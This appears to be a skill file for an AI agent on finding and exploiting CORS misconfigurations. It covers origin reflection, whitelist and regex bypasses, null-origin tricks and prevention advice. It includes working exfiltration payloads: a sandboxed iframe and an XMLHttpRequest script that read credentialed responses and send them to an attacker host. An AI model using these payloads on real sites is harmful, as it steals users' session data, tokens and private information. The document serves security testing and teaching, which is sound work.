---
name: cors
description: "Find and exploit CORS misconfigurations: ACAO origin reflection, whitelist/regex bugs, null origin, credentials, trusted-origin XSS, preflight behavior, and prevention. Use when cross-origin data access is permitted."
---

# CORS misconfiguration

CORS relaxes the same-origin policy in a controlled way. Misconfigurations can
let an attacker's origin read authenticated responses from the target.

Related skills: `csrf`, `xss-finding`, `api-testing`.

## 1. Understand the relevant headers

- `Origin: https://attacker.example` sent by browser
- `Access-Control-Allow-Origin` (ACAO): exact origin or `*`
- `Access-Control-Allow-Credentials: true` (ACAC): required for cookies
- `Access-Control-Allow-Methods` / `Allow-Headers`
- Preflight: browser sends `OPTIONS` for non-simple requests; server must allow
  origin, method, headers.

Credentials + `*` is invalid in browsers; some servers reflect the arbitrary
`Origin` instead, which is worse.

## 2. Test for misconfigurations

Send a normal request with an attacker-controlled `Origin` header and inspect
response headers. In `bctl`, use `fetch` from an attacker-controlled page/session
or inspect `bctl network`; in Burp, replay with modified `Origin`.

Look for:

- **Arbitrary origin reflection**:
  ```http
  Origin: https://attacker.example
  Access-Control-Allow-Origin: https://attacker.example
  Access-Control-Allow-Credentials: true
  ```
  Any site can read authenticated responses.
- **Whitelist mistakes**:
  - Suffix match: allowed if ends with `normal-website.com` -> register
    `hackersnormal-website.com`.
  - Prefix match: allowed if starts with `normal-website.com` ->
    `normal-website.com.attacker.example`.
  - Regex without anchors (`/normal-website\.com/`) -> use as substring or
    `evilnormal-website.com`.
  - Subdomain wildcard trust: `*.normal-website.com` -> if you can control a
    subdomain (or find XSS on one), you can read data.
- **`null` origin trusted**:
  ```http
  Origin: null
  ```
  Generate a `null` Origin request from a sandboxed iframe:
  ```html
  <iframe sandbox="allow-scripts allow-top-navigation allow-forms"
    src="data:text/html,<script>fetch('https://target/sensitive',{credentials:'include'}).then(r=>r.text()).then(t=>location='https://attacker/?'+btoa(t))</script>">
  </iframe>
  ```
  Also works from `file://`, data URLs, serialized origins.
- **Trusted vulnerable origin**: CORS trusts `sub.target.com`, and that origin
  has XSS; use the XSS to make credentialed CORS requests from a trusted origin.
- **CORS on non-simple methods**: test `PUT/PATCH/DELETE`, JSON content types,
  preflight responses; misconfigured preflight may allow them.

## 3. Exploitation

From attacker origin, send:

```js
var req = new XMLHttpRequest();
req.onload = () => {
  location = 'https://attacker.example/log?' + encodeURIComponent(this.responseText);
};
req.open('GET', 'https://target.example/sensitive', true);
req.withCredentials = true;
req.send();
```

Or `fetch(url, {credentials:'include'})` and exfiltrate response. Target
endpoints that return API keys, CSRF tokens, session data, user profiles, or
private messages.

CORS is not a CSRF defense: a permissive CORS policy lets you read the response
after a request; CSRF only needs the request to be sent.

## 4. Prevention

- Allowlist exact origins (scheme + host + port) and reflect only those;
  compare exact string/URL parsing, not regex substring.
- Do not trust `null` origin except for tightly controlled local development.
- Do not use `Access-Control-Allow-Origin: *` with credentials; never reflect
  arbitrary Origin with `Allow-Credentials: true`.
- Restrict CORS to endpoints/data that genuinely need cross-origin access.
- Validate `Origin`/preflight and apply normal authz to APIs.
- For sensitive APIs, avoid cookie auth for cross-origin use; use scoped tokens.
